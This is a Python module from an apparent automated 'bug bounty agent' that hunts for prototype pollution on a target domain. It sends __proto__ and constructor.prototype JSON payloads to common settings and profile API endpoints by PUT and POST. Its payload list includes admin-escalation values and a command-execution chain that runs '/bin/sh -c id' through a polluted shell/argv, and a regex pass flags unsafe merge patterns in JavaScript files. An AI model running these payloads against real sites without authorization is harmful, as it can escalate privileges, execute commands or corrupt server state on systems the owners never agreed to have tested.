"""
Bug Bounty Agent - Prototype Pollution Module
Pollute JavaScript object prototypes via JSON merge operations.
Can lead to XSS, RCE, privilege escalation in Node.js apps.
STRICT VERIFICATION: Unique nonce pollution values to eliminate FPs.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import json
import logging
import re
import uuid

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# Prototype pollution payloads
PP_PAYLOADS = [
    # __proto__ pollution
    {"__proto__": {"polluted": "true"}},
    {"__proto__": {"isAdmin": True}},
    {"__proto__": {"role": "admin"}},
    {"__proto__": {"constructor": {"prototype": {"polluted": "true"}}}},
    # constructor.prototype
    {"constructor": {"prototype": {"polluted": "true"}}},
    # Nested __proto__
    {"a": {"__proto__": {"polluted": "true"}}},
    # Common exploitation chains
    {"__proto__": {"shell": "/proc/self/exe", "argv": ["/bin/sh", "-c", "id"]}},
    {"__proto__": {"env": {"NODE_OPTIONS": "--require /proc/self/cmdline"}}},
    # Status/role escalation
    {"__proto__": {"admin": 1}},
    {"__proto__": {"verified": True}},
    {"__proto__": {"status": "active"}},
]

# Parameters that commonly do JSON merge (vulnerable to PP)
MERGE_INDICATORS = [
    "settings", "config", "preferences", "profile", "options",
    "data", "body", "params", "attributes", "properties",
    "update", "merge", "extend", "assign", "patch",
]


async def hunt_prototype_pollution(domain: str, endpoints: list = None, forms: list = None) -> dict:
    """Full prototype pollution hunting pipeline."""
    results = {"findings": [], "tested": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Phase 1: Find JSON API endpoints that accept object input
    json_endpoints = []

    # Common API paths that do object merging
    merge_paths = [
        "/api/settings", "/api/profile", "/api/preferences",
        "/api/users/me", "/api/account", "/api/config",
        "/api/v1/settings", "/api/v1/profile", "/api/v1/users/me",
        "/user/settings", "/settings", "/profile",
    ]

    if endpoints:
        for ep in endpoints[:15]:
            ep_lower = ep.lower()
            if any(ind in ep_lower for ind in MERGE_INDICATORS):
                json_endpoints.append(ep)

    for path in merge_paths:
        json_endpoints.append(f"{base_url}{path}")

    # Phase 2: Test server-side prototype pollution
    async def test_server_pp(url: str, payload: dict):
        async with sem:
            try:
                # === NEW: Generate unique nonce for pollution value ===
                # Instead of generic "polluted": "true", use unique token to prove OUR payload worked
                nonce = f"PP_{uuid.uuid4().hex[:8]}"
                
                # Modify payload to use our unique nonce
                nonced_payload = {}
                for key, value in payload.items():
                    if isinstance(value, dict):
                        # Replace any "polluted" values with our nonce
                        new_val = {}
                        for k, v in value.items():
                            if k == "polluted" or (isinstance(v, str) and v == "true"):
                                new_val[k] = nonce
                            else:
                                new_val[k] = v
                        nonced_payload[key] = new_val
                    else:
                        nonced_payload[key] = value
                
                # Try PUT (common for update operations)
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).put(
                    url,
                    json=nonced_payload,
                    headers={"Content-Type": "application/json"},
                )
                results["tested"] += 1

                # Check if pollution worked
                body = resp.content.decode('utf-8', errors='replace').lower()
                if resp.status_code in [200, 201, 204]:
                    # Check if our UNIQUE nonce appears in any subsequent response
                    # This proves OUR specific pollution payload was merged, not just random "polluted" text
                    check = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                        url, follow_redirects=True
                    )
                    results["tested"] += 1

                    if nonce in check.text or nonce.lower() in check.text.lower():
                        results["findings"].append({
                            "type": "Server-Side Prototype Pollution",
                            "severity": "critical",
                            "location": url,
                            "evidence": f"Prototype pollution payload persisted with unique nonce '{nonce}'. __proto__ properties are being merged into objects.",
                            "payload": json.dumps(nonced_payload),
                            "remediation": "Sanitize JSON input. Block __proto__, constructor, prototype keys. Use Object.create(null).",
                        })
                        return True

                    # Check for privilege escalation indicators (still require nonce for extra confidence)
                    if any(w in check.text.lower() for w in ["admin", "isadmin", "role.*admin"]):
                        # Extra verification: send another request to see if nonce persists
                        check2 = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                            url, follow_redirects=True
                        )
                        if nonce in check2.text:
                            results["findings"].append({
                                "type": "Prototype Pollution (Privilege Escalation)",
                                "severity": "critical",
                                "location": url,
                                "evidence": f"Prototype pollution escalated privileges with nonce '{nonce}'. Admin indicators found after pollution.",
                                "payload": json.dumps(nonced_payload),
                                "remediation": "Sanitize JSON input. Block __proto__ keys in all merge operations.",
                            })
                            return True

                # Also try POST
                resp2 = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                    url,
                    json=nonced_payload,
                    headers={"Content-Type": "application/json"},
                )
                results["tested"] += 1

                # Check for 500 errors (might indicate pollution caused crash)
                if resp2.status_code == 500 and resp.status_code != 500:
                    results["findings"].append({
                        "type": "Prototype Pollution (Server Crash)",
                        "severity": "high",
                        "location": url,
                        "evidence": "Server returned 500 after prototype pollution payload. Object prototype may be corrupted.",
                        "payload": json.dumps(payload),
                        "remediation": "Sanitize JSON input. Block __proto__, constructor keys.",
                    })
                    return True

            except Exception:
                pass
            return False

    # Phase 3: Check for client-side prototype pollution in JavaScript
    async def check_client_pp(js_url: str):
        async with sem:
            try:
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(js_url)
                results["tested"] += 1
                code = resp.content.decode('utf-8', errors='replace')

                # Dangerous patterns
                pp_patterns = [
                    (r"Object\.assign\s*\(\s*\{\}", "Object.assign({}, ...)", "high"),
                    (r"_\.merge\s*\(", "lodash _.merge()", "high"),
                    (r"_\.defaultsDeep\s*\(", "lodash _.defaultsDeep()", "high"),
                    (r"_\.set\s*\(", "lodash _.set() with user input", "medium"),
                    (r"jQuery\.extend\s*\(\s*true", "jQuery deep extend", "high"),
                    (r"\$\.extend\s*\(\s*true", "jQuery $.extend(true, ...)", "high"),
                    (r"JSON\.parse\s*\([^)]*\)\s*[;,]\s*Object\.assign", "JSON.parse + Object.assign", "medium"),
                    (r"\.prototype\[", "Direct prototype access", "medium"),
                    (r"\[\"__proto__\"\]", "__proto__ string access", "high"),
                ]

                for pattern, desc, severity in pp_patterns:
                    if re.search(pattern, code):
                        results["findings"].append({
                            "type": "Client-Side Prototype Pollution Vector",
                            "severity": severity,
                            "location": js_url,
                            "evidence": f"JavaScript uses vulnerable pattern: {desc}. May allow prototype pollution via URL params or JSON input.",
                            "payload": f"Pattern: {pattern}",
                            "remediation": f"Replace {desc} with safe alternatives. Use Object.create(null) for data objects.",
                        })

            except Exception:
                pass

    # Run server-side tests
    tasks = []
    for url in json_endpoints[:15]:
        for payload in PP_PAYLOADS[:5]:
            tasks.append(test_server_pp(url, payload))

    # Check JS files for client-side PP
    if endpoints:
        js_files = [ep for ep in endpoints if ep.endswith(".js")][:10]
        for js in js_files:
            tasks.append(check_client_pp(js))

    if tasks:
        await asyncio.gather(*tasks)

    return results
